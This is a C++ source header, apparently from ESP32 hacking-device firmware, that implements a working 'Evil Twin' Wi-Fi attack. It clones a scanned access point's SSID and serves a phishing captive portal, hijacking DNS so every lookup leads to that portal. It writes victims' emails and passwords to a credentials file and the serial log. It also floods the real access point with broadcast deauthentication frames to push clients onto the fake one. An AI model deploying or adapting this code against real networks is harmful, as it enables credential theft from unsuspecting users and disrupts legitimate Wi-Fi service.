#pragma once
// Evil Twin - FAITHFUL port of V1 startEvilTwin() + createCaptivePortal() path.
// Scan -> target picker (the V1 showWifiList render) -> attack: clone the AP,
// run the captive portal serving the CONFIGURED portal page from SD (config key
// "portal_file", via Storage; same page the captive portal / Change Portal use),
// honour the configured portal AP password ("portal_pass": WPA2 when >= 8 chars, else
// open), substitute the "192.168.4.1" placeholder with the real portal IP when
// reached via STA (V1 servePortalFileWithReplace), capture credentials to
// /evil/credentials.txt (exact V1 format), and deauth the real AP concurrently.
// Attack screen is pixel-exact to V1 (title/SSID/Channel at size 1.5,
// Deauth/Client counters at y=60).
#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/theme.h"
#include "../../core/wifi_raw.h"
#include "../../core/board.h"   // boardLed/boardLedOff (V1 NeoPixel capture + stop cues)
#include "../../core/layout.h"
#include "../../core/wifi_bands.h"   // dual-band support (ensureDualBand, no-op off EVIL_DUALBAND)
#include "../../core/marquee.h"      // shared focused-row SSID marquee (unified AP-list scroll)

namespace evil {
namespace eviltwin_detail {

// File-static state for the WebServer route lambdas (modules are header-only,
// included once into registry.cpp, so this is a single instance).
static String      g_portalFile = "/evil/sites/normal.html";  // loaded from config at attack
static String      g_clonedSSID;
static String      g_staIP = "192.168.4.1";   // STA IP captured at portal start (V1 ipSTA)
static WebServer*  g_server = nullptr;
static DNSServer   g_dns;
static volatile uint32_t g_captured = 0;

// V1 saveCredentials(): append to /evil/credentials.txt in the exact format.
inline void saveCredentials(const String& email, const String& password,
                            const String& portalName, const String& ssid) {
  fs::File f = storage().open("/evil/credentials.txt", "a");
  if (!f) return;
  f.println("-- Email -- \n" + email);
  f.println("-- Password -- \n" + password);
  f.println("-- Portal -- \n" + portalName);
  f.println("-- SSID -- \n" + ssid);
  f.println("------------------");
  f.close();
  ++g_captured;
  // V1 saveCredentials (ino:7029-7038): blue NeoPixel double-flash on capture,
  // gated by ledOn. Same blocking 2x150ms as V1 (this runs in the WebServer
  // handler on the main loop, not a WiFi task). boardLed honors the ledOn setting.
  for (int i = 0; i < 2; i++) { boardLed(0, 0, 255); delay(150); boardLedOff(); delay(150); }
  Serial.println(" !!! Credentials " + email + ":" + password + " saved !!! ");
}

inline String portalName() {
  // V1 shows selectedPortalFile.substring(12) (strips "/evil/sites/").
  return g_portalFile.length() > 12 ? g_portalFile.substring(12) : g_portalFile;
}

inline void servePortalPage() {
  fs::File f = storage().open(g_portalFile.c_str(), "r", false);
  if (f) { g_server->streamFile(f, "text/html"); f.close(); }
  else   { g_server->send(404, "text/plain", "File not found"); }
}

// V1 servePortalFileWithReplace(): stream the page in 512-byte chunks, swapping
// the "192.168.4.1" placeholder for the real portal IP (used when the request
// arrives on the STA interface, so forms/assets point at the reachable IP).
inline void servePortalReplace(const String& replaceIP) {
  fs::File f = storage().open(g_portalFile.c_str(), "r", false);
  if (!f) { g_server->send(404, "text/plain", "File not found"); return; }
  g_server->setContentLength(CONTENT_LENGTH_UNKNOWN);
  g_server->send(200, "text/html", "");
  const size_t bufSize = 512;
  // "192.168.4.1" (11 bytes) can straddle a 512-byte read boundary. Carry only a
  // trailing PARTIAL placeholder (a strict prefix of the needle, <=10 bytes) into
  // the next read via the SAME buf, so a split placeholder is reassembled and
  // replaced. A *complete* placeholder is always fully inside buf[0..emit) and
  // gets replaced here; we must not clip its trailing '1' (which also starts the
  // needle), so the hold-back start is pinned past the last complete match. No new
  // buffer: carry reuses the head of buf, which already has a +1 slack byte.
  const char* const needle = "192.168.4.1";
  const size_t needleLen = 11;        // strlen(needle)
  const size_t keep = needleLen - 1;  // 10: longest possible partial prefix
  char buf[bufSize + 1];
  size_t carry = 0;
  while (true) {
    size_t got = f.available() ? f.readBytes(buf + carry, bufSize - carry) : 0;
    size_t total = carry + got;
    if (total == 0) break;
    bool last = (got == 0) || !f.available();   // forward-progress: flush on no-read or EOF
    buf[total] = '\0';
    size_t emit = total;
    if (!last) {
      // End of the last complete placeholder (greedy, non-overlapping, matching
      // String::replace). A trailing partial may only begin at or after it.
      size_t lastEnd = 0;
      for (const char* p = buf; (p = strstr(p, needle)) != nullptr; ) {
        lastEnd = (size_t)(p - buf) + needleLen;
        p = buf + lastEnd;
      }
      size_t kmax = keep;
      if (total - lastEnd < kmax) kmax = total - lastEnd;
      size_t hold = 0;
      for (size_t k = kmax; k >= 1; k--) {
        if (memcmp(buf + total - k, needle, k) == 0) { hold = k; break; }
      }
      emit = total - hold;
    }
    char saved = buf[emit];   // buf[emit] is the first carried byte; restore it below
    buf[emit] = '\0';
    String chunk(buf);
    chunk.replace(needle, replaceIP);
    g_server->sendContent(chunk);
    carry = total - emit;
    if (carry) { buf[emit] = saved; memmove(buf, buf + emit, carry); }
    if (last) break;
  }
  f.close();
  g_server->sendContent("");
  g_server->client().stop();
}

// V1 getSelectedPortalIP: AP IP from the "Captive IP" toggle (portal_ip_sel): 1 =>
// 172.0.0.1, else 192.168.4.1. Evil Twin had hardcoded 192.168.4.1, so a 172-mode
// selection gave the wrong AP subnet/gateway AND the AP-subnet client detection below
// never matched (clients were on 172.0.0.x), serving a page with a stale 192.168.4.1.
inline IPAddress apIPSel() {
  return storage().cfgInt("portal_ip_sel", 0) == 1 ? IPAddress(172, 0, 0, 1)
                                                    : IPAddress(192, 168, 4, 1);
}

inline void handleRoot() {
  String email    = g_server->arg("email");
  String password = g_server->arg("password");
  if (email.length() && password.length()) {
    saveCredentials(email, password, portalName(), g_clonedSSID);
    g_server->send(200, "text/plain", "Credentials Saved");
    return;
  }
  // V1 "/" handler (default portalIpIndex 0): AP-subnet clients get the page
  // as-is (placeholder already correct); clients reaching us via the STA side
  // get "192.168.4.1" substituted for the STA IP.
  IPAddress ap = apIPSel();
  IPAddress cip = g_server->client().remoteIP();
  // AP-subnet clients get the page with the AP IP substituted (a no-op in 192 mode, where
  // the placeholder already equals the AP IP); STA-side clients get the STA IP.
  if (cip[0] == ap[0] && cip[1] == ap[1] && cip[2] == ap[2]) servePortalReplace(ap.toString());
  else                                                       servePortalReplace(g_staIP);
}

inline void handleNotFound() { servePortalPage(); }

}  // namespace eviltwin_detail

class EvilTwinModule : public Module {
 public:
  const char* name() const override { return "Evil Twin"; }
  uint32_t    caps() const override { return CAP_WIFI; }
  uint16_t    heapBudgetK() const override { return 55; }

  bool enter(Context& ctx) override {
    radio().acquire(Radio::WIFI);
    WiFi.disconnect();
    bands::ensureDualBand();   // dual-band scan + 5GHz-capable set_channel on the C5 (no-op elsewhere)
    scanProgress(ctx);
    n_ = WiFi.scanNetworks();
    if (n_ < 0) n_ = 0; if (n_ > kMax) n_ = kMax;
    for (int i = 0; i < n_; ++i) {
      ssid_[i]   = WiFi.SSID(i);
      rssi_[i]   = WiFi.RSSI(i);
      chan_[i]   = (uint8_t)WiFi.channel(i);
      locked_[i] = WiFi.encryptionType(i) != WIFI_AUTH_OPEN;
      const uint8_t* b = WiFi.BSSID(i); if (b) memcpy(bssid_[i], b, 6); else memset(bssid_[i], 0, 6);
    }
    state_ = PICK; sel_ = 0; dirty_ = true;
    return true;
  }

  Tick loop(Context& ctx) override {
    if (state_ == PICK) {
      switch (ctx.nav) {
        case Nav::BACK:   return Tick::DONE;
        case Nav::UP:     if (n_) { sel_ = (sel_ - 1 + n_) % n_; dirty_ = true; } break;
        case Nav::DOWN:   if (n_) { sel_ = (sel_ + 1) % n_;      dirty_ = true; } break;
        case Nav::SELECT: if (n_) startAttack(ctx); break;
        default: break;
      }
      if (dirty_ && state_ == PICK) { drawList(ctx); dirty_ = false; }
      else if (state_ == PICK && mq_.advance(ctx.display, focW_, focSz_)) dirty_ = true;   // scroll the focused SSID via a normal redraw
      return Tick::CONTINUE;
    }

    // ATTACK
    eviltwin_detail::g_dns.processNextRequest();
    eviltwin_detail::g_server->handleClient();
    if (ctx.nav == Nav::BACK) return Tick::DONE;
    uint32_t now = millis();
    if (now - lastUpdate_ > 100) {
      lastUpdate_ = now;
      deauth(bssid_[sel_], chan_[sel_]);
      ++packetCount_;
      drawAttack(ctx);
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    if (state_ == ATTACK) {
      stopPortal();
      // V1: stopCaptivePortal() -> waitAndReturnToMenu("  Portal Stopped"), then
      // startEvilTwin -> waitAndReturnToMenu("Evil Twin Stopped"): TWO sequential
      // 1.5s centered messages (size 1.5, menuTextUnFocusedColor) before the
      // kernel redraws the menu.
      showCentered(ctx, "  Portal Stopped");
      showCentered(ctx, "Evil Twin Stopped");
    }
    WiFi.scanDelete();
    WiFi.disconnect(true, false);
    radio().release();
  }

 private:
  enum State { PICK, ATTACK };
  static constexpr int kMax = 30;
  static constexpr int ROW_H = 13, LEFT_PAD = 2, ICON_W = 28, SCROLL_W = 4;

  // #25: blocking Y/N popup (mirrors web_crawler confirmPopupCrawl). Keyboard
  // 'y'/'n'; keyboard-less boards use LEFT/SELECT = Yes, RIGHT/BACK = No.
  bool confirmPopup(Context& ctx, const char* l1, const char* l2) {
    Display& d = ctx.display;
    d.clear(theme().menuBg);
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
    int w1 = d.textWidth(l1), x1 = (d.width() - w1) / 2; if (x1 < 0) x1 = 0;
    int w2 = d.textWidth(l2), x2 = (d.width() - w2) / 2; if (x2 < 0) x2 = 0;
    d.text(x1, d.height() / 2 - lay::px(d, 14), l1);
    d.text(x2, d.height() / 2, l2);
    d.setText(color::Green, theme().menuBg, lay::title(d)); d.text(lay::px(d, 60), d.height() - lay::px(d, 18), "Y");
    d.setText(color::Red, theme().menuBg, lay::title(d));   d.text(d.width() - lay::px(d, 60), d.height() - lay::px(d, 18), "N");
    d.flush();
    Input* in = board().input;
    in->setConfirmMode(true);   // touch: tap the "Y" (left) / "N" (right) half to answer
    for (;;) {
      in->update();
      Nav n = in->next(); char k = in->nextChar();
      if (k == 'y' || k == 'Y' || n == Nav::LEFT  || n == Nav::SELECT) { in->setConfirmMode(false); return true; }
      if (k == 'n' || k == 'N' || n == Nav::RIGHT || n == Nav::BACK)   { in->setConfirmMode(false); return false; }
      delay(10);
    }
  }

  // #25: blocking twin-AP password entry. Returns false on BACK (keep configured
  // behavior). ENTER confirms; an empty string = open AP. Input is masked.
  bool enterPassword(Context& ctx, String& out) {
    Display& d = ctx.display;
    Input* in = board().input;
    in->setTextMode(true);
    out = ""; bool dirty = true;
    for (;;) {
      if (dirty) {
        d.clear(theme().menuBg);
        d.fillRect(0, 0, d.width(), lay::px(d, 14), 0x0841);
        d.drawFastHLine(0, lay::px(d, 14), d.width(), color::Orange);
        d.setText(color::Orange, 0x0841, lay::body(d)); d.text(lay::px(d, 3), lay::px(d, 3), "TWIN AP PASSWORD");
        d.setText(color::White, theme().menuBg, lay::title(d));
        d.text(lay::px(d, 5), lay::px(d, 26), "Empty = open AP");
        String masked; for (size_t i = 0; i < out.length(); ++i) masked += '*';
        d.text(lay::px(d, 5), lay::px(d, 48), masked.length() ? masked.c_str() : "_");
        d.setText(color::DarkGray, theme().menuBg, lay::body(d));
        d.text(lay::px(d, 5), d.height() - lay::px(d, 12), "[ENTER] ok   [BACK] cancel");
        d.flush(); dirty = false;
      }
      in->update();
      Nav n = in->next(); char k = in->nextChar();
      if (n == Nav::BACK)                           { in->setTextMode(false); return false; }
      if (n == Nav::SELECT || k == '\r' || k == '\n') { in->setTextMode(false); return true; }
      if (k == '\b')                   { if (out.length()) { out.remove(out.length() - 1); dirty = true; } }
      else if (k >= ' ' && k < 127)    { if (out.length() < 63) { out += k; dirty = true; } }
      delay(8);
    }
  }

  // ---- attack lifecycle ----
  void startAttack(Context& ctx) {
    eviltwin_detail::g_clonedSSID = ssid_[sel_];
    // #25: a secured (non-open) target should usually be twinned by a secured
    // AP so the clone looks legitimate. Ask the user, and if they accept let
    // them type the twin AP password here. Open targets keep the configured
    // portal behavior unchanged (no prompt). BACK/decline => configured pass.
    pwOverrideSet_ = false; pwOverride_ = "";
    if (locked_[sel_] && confirmPopup(ctx, "Target is secured.", "Set twin AP password?")) {
      String pw;
      if (enterPassword(ctx, pw)) { pwOverride_ = pw; pwOverrideSet_ = true; }
    }
    createPortal(ssid_[sel_]);
    state_ = ATTACK; packetCount_ = 0; lastUpdate_ = 0;
    // V1 header (size 1.5, cursor 5,10, three println lines).
    Display& d = ctx.display;
    d.clear(color::Black);
    // Module title bar (V2 UI consistency) in place of the bare "== Evil Twin Mode ==".
    d.fillRect(0, 0, d.width(), lay::px(d, 14), 0x0841);
    d.drawFastHLine(0, lay::px(d, 14), d.width(), color::Orange);
    d.setText(color::Orange, 0x0841, lay::body(d)); d.text(lay::px(d, 3), lay::px(d, 3), "EVIL TWIN");
    d.setText(color::White, color::Black, lay::title(d));
    d.text(lay::px(d, 5), lay::px(d, 22), (String("SSID : ") + ssid_[sel_]).c_str());
    d.text(lay::px(d, 5), lay::px(d, 34), (String("Channel : ") + (int)chan_[sel_]).c_str());
    d.flush();
  }

  void createPortal(const String& targetSSID) {
    // V1 createCaptivePortal (ino:4919-4923): empty cloned SSID falls back to
    // "Evil-M5Core2", and any SSID < 2 chars (e.g. a hidden AP) to "Evil-Cardputer",
    // so softAP never starts with an empty/too-short SSID. The raw target is still
    // used for credential capture (g_clonedSSID, set in startAttack).
    String ssid = targetSSID.isEmpty() ? "Evil-M5Core2" : targetSSID;
    if (ssid.length() < 2) ssid = "Evil-Cardputer";
    // V1 restoreConfigParameter("portal_file") + captivePortalPassword: serve the
    // configured page and honour the configured portal AP password (keys match the
    // V2 captive portal: portal_cfg::KEY_SITE="portal_file", KEY_PORTAL_PASS=
    // "portal_pass"). The AP SSID is the cloned target (ssid arg), not from config.
    eviltwin_detail::g_portalFile = storage().cfgStr("portal_file", "/evil/sites/normal.html");
    // #25: a password typed at attack start (secured target) overrides the
    // configured portal_pass for this run; otherwise fall back to config (V1).
    String pass = pwOverrideSet_ ? pwOverride_ : storage().cfgStr("portal_pass", "");
    WiFi.mode(WIFI_MODE_APSTA);
    esp_wifi_set_protocol(WIFI_IF_AP,  WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G | WIFI_PROTOCOL_11N);
    esp_wifi_set_protocol(WIFI_IF_STA, WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G | WIFI_PROTOCOL_11N);
    IPAddress apIP = eviltwin_detail::apIPSel();   // honour portal_ip_sel (V1 getSelectedPortalIP)
    WiFi.softAPConfig(apIP, apIP, IPAddress(255, 255, 255, 0));
    // V1 createCaptivePortal (ino:4954-4967): open AP iff the password is empty,
    // otherwise WPA2 at ANY length (no >=8 gate); on softAP failure retry with
    // library defaults. Matches V2's own shared captive portal.
    bool ap_ok = pass.isEmpty() ? WiFi.softAP(ssid.c_str(), nullptr, 1, false, 10)
                                : WiFi.softAP(ssid.c_str(), pass.c_str(), 1, false, 10);
    if (!ap_ok) WiFi.softAP(ssid.c_str());
    eviltwin_detail::g_staIP = WiFi.localIP().toString();

    static WebServer s_srv(80);
    eviltwin_detail::g_server = &s_srv;
    // WebServer::on() appends a handler every call and never frees it, so register
    // the routes exactly once per boot (V1 s_portalRoutesDone). softAP/DNS/begin
    // below still run each entry; the routes persist on the server instance.
    static bool s_routesDone = false;
    if (!s_routesDone) {
      s_srv.on("/", HTTP_GET, eviltwin_detail::handleRoot);
      s_srv.onNotFound(eviltwin_detail::handleNotFound);
      s_routesDone = true;
    }
    s_srv.begin();
    eviltwin_detail::g_dns.start(53, "*", WiFi.softAPIP());
    Serial.println("Portal " + ssid + " Deployed with " +
                   eviltwin_detail::portalName() + " Portal !");
  }

  void stopPortal() {
    eviltwin_detail::g_dns.stop();
    if (eviltwin_detail::g_server) eviltwin_detail::g_server->stop();
    WiFi.softAPdisconnect(true);
    // V1 stopCaptivePortal (ino:7052-7059): red NeoPixel cue on portal stop,
    // gated by ledOn: red for 250ms then off. Fires after teardown, before the
    // "Portal Stopped"/"Evil Twin Stopped" notices (V1 waitAndReturnToMenu order).
    boardLed(255, 0, 0); delay(250); boardLedOff();
  }

  // V1 waitAndReturnToMenu(): clear screen, print the message centered (single
  // line here) at text size 1.5 in menuTextUnFocusedColor, hold 1.5s.
  void showCentered(Context& ctx, const char* msg) {
    Display& d = ctx.display;
    d.clear(theme().menuBg);
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
    int w = d.textWidth(msg);
    int x = (d.width() - w) / 2;   if (x < 0) x = 0;
    int y = (d.height() - lay::px(d, 12)) / 2; if (y < 0) y = 0;   // V1 single-line centering
    d.text(x, y, msg);
    d.flush();
    delay(1500);
  }

  // V1 sendDeauthPacketAuto(): 26-byte broadcast deauth, AP MAC as src+bssid.
  void deauth(const uint8_t* apMac, uint8_t channel) {
    uint8_t pkt[26] = {
      0xC0, 0x00, 0x3A, 0x01,
      0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
      0,0,0,0,0,0, 0,0,0,0,0,0,
      0x00, 0x00, 0x07, 0x00
    };
    memcpy(&pkt[10], apMac, 6);
    memcpy(&pkt[16], apMac, 6);
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    for (int i = 0; i < 10; ++i) { esp_wifi_80211_tx(WIFI_IF_STA, pkt, sizeof(pkt), false); delay(1); }
    // V1 sendDeauthPacketAuto (ino:21930-21931): two serial lines per deauth cycle.
    Serial.println(F("Deauth packets sent"));
    Serial.println(F("==============================="));
  }

  // ---- attack screen (pixel-exact V1) ----
  void drawAttack(Context& ctx) {
    Display& d = ctx.display;
    // V1 fillRect(0,60,240,40,menuBackgroundColor): clear the counter area to the
    // theme background (not hardcoded black) so it matches when the theme bg != black.
    d.fillRect(0, lay::px(d, 60), d.width(), lay::px(d, 40), theme().menuBg);
    d.setText(color::White, theme().menuBg, lay::title(d));
    char l[24];
    snprintf(l, sizeof(l), "Deauth : %d", packetCount_); d.text(lay::px(d, 5), lay::px(d, 60), l);
    snprintf(l, sizeof(l), "Client : %d", getConnected()); d.text(lay::px(d, 5), lay::px(d, 72), l);
    d.flush();
  }

  static int getConnected() {
    wifi_sta_list_t sl; memset(&sl, 0, sizeof(sl));
    if (esp_wifi_ap_get_sta_list(&sl) != ESP_OK) return 0;
    return (int)sl.num;
  }

  // ---- faithful target list (V1 showWifiList) ----
  void scanProgress(Context& ctx) {
    Display& d = ctx.display;
    d.clear(theme().menuBg);
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
    d.text(lay::px(d, 12), d.height() / 2, "Scan in progress... ");
    d.flush();
  }

  void drawRssiBars(Display& d, int x, int y, int32_t rssi, Color fg) {
    int lvl = rssi > -65 ? 4 : rssi > -75 ? 3 : rssi > -85 ? 2 : rssi > -95 ? 1 : 0;
    for (int i = 0; i < 4; ++i) {
      int h = lay::px(d, 3) + i * lay::px(d, 2), bx = x + i * lay::px(d, 3), by = y + (lay::px(d, ROW_H) - lay::px(d, 2)) - h;
      lay::signalBar(d, bx, by, lay::px(d, 2), h, i < lvl, color::White, fg);
    }
  }
  void drawLockIcon(Display& d, int x, int y, bool locked, Color fg) {
    if (!locked) return;
    const Color c = lay::rowInk(color::White, fg);
    d.drawRoundRect(x, y + lay::px(d, 2), lay::px(d, 8), lay::px(d, 6), lay::px(d, 1), c);
    d.drawLine(x + lay::px(d, 2), y + lay::px(d, 2), x + lay::px(d, 2), y, c);
    d.drawLine(x + lay::px(d, 5), y + lay::px(d, 2), x + lay::px(d, 5), y, c);
    d.drawLine(x + lay::px(d, 2), y, x + lay::px(d, 5), y, c);
  }
  String trunc(Display& d, String s, int maxW) {
    if (maxW <= 0) return String("");
    if (d.textWidth(s.c_str()) <= maxW) return s;
    while (s.length() && d.textWidth((s + "...").c_str()) > maxW) s.remove(s.length() - 1);
    return s + "...";
  }
  void drawScrollbar(Display& d, int start, int visible, int total) {
    const int scrollW = lay::px(d, SCROLL_W);
    int H = d.height(), x = d.width() - scrollW;
    d.fillRect(x, 0, scrollW, H, theme().menuBg);
    if (total <= visible) return;
    int thumbH = (H * visible) / total; if (thumbH < lay::px(d, 8)) thumbH = lay::px(d, 8);
    int maxStart = total - visible; if (maxStart < 1) maxStart = 1;
    d.fillRect(x + lay::px(d, 1), (H - thumbH) * start / maxStart, scrollW - lay::px(d, 2), thumbH, color::White);
  }
  void drawList(Context& ctx) {
    Display& d = ctx.display;
    const int scrollW = lay::px(d, SCROLL_W), leftPad = lay::px(d, LEFT_PAD),
              iconW = lay::px(d, ICON_W), rowH = lay::px(d, ROW_H);
    const int listW = d.width() - scrollW, listH = d.height(), rows = listH / rowH;
    int start = sel_ - rows / 2; if (start < 0) start = 0;
    int maxStart = n_ - rows; if (maxStart < 0) maxStart = 0;
    if (start > maxStart) start = maxStart;
    d.fillRect(0, 0, listW, listH, theme().menuBg);
    for (int r = 0; r < rows; ++r) {
      int i = start + r; if (i >= n_) break;
      int y = r * rowH;
      bool foc = (i == sel_);
      Color fg = foc ? theme().menuTextFocus : theme().menuTextUnfoc, bg = foc ? theme().menuSelBg : theme().menuBg;
      if (foc) d.fillRect(0, y, listW, rowH, theme().menuSelBg);
      char meta[24]; snprintf(meta, sizeof(meta), "ch%d %ddBm", chan_[i] ? chan_[i] : 0, (int)rssi_[i]);
      d.setText(fg, bg, lay::body(d));
      int metaW = d.textWidth(meta), metaX = listW - metaW - lay::px(d, 2);
      if (metaX < leftPad + iconW + lay::px(d, 6)) metaX = leftPad + iconW + lay::px(d, 6);
      drawRssiBars(d, leftPad, y, rssi_[i], fg);
      drawLockIcon(d, leftPad + lay::px(d, 12), y + lay::px(d, 1), locked_[i], fg);
      int textX = leftPad + iconW, maxTextW = metaX - textX - lay::px(d, 2); if (maxTextW < 0) maxTextW = 0;
      float ssidSz = 1.3f * lay::scale(d);
      if (foc) {   // scroll the focused SSID when it overflows (unified AP-list marquee)
        mq_.setFocus((uint32_t)i, ssid_[i].c_str());
        char vbuf[64]; mq_.visible(d, vbuf, sizeof vbuf, maxTextW, ssidSz);
        d.setText(fg, bg, ssidSz);
        d.text(textX, y + lay::px(d, 1), vbuf);
        focW_ = maxTextW; focSz_ = ssidSz;
      } else {
        d.setText(fg, bg, ssidSz);
        d.text(textX, y + lay::px(d, 1), trunc(d, ssid_[i], maxTextW).c_str());
      }
      d.setText(fg, bg, lay::body(d));
      d.text(metaX, y + lay::px(d, 1), meta);
    }
    drawScrollbar(d, start, rows, n_);
    d.flush();
  }

  State    state_ = PICK;
  int      n_ = 0, sel_ = 0;
  bool     dirty_ = true;
  Marquee  mq_;                 // focused-SSID scroll (shared AP-list marquee)
  int      focW_ = 0; float focSz_ = 1.0f;
  int      packetCount_ = 0;
  uint32_t lastUpdate_ = 0;
  bool     pwOverrideSet_ = false;   // #25: twin AP password typed at attack start
  String   pwOverride_;
  String   ssid_[kMax];
  int32_t  rssi_[kMax];
  uint8_t  chan_[kMax];
  bool     locked_[kMax];
  uint8_t  bssid_[kMax][6];
};

}  // namespace evil
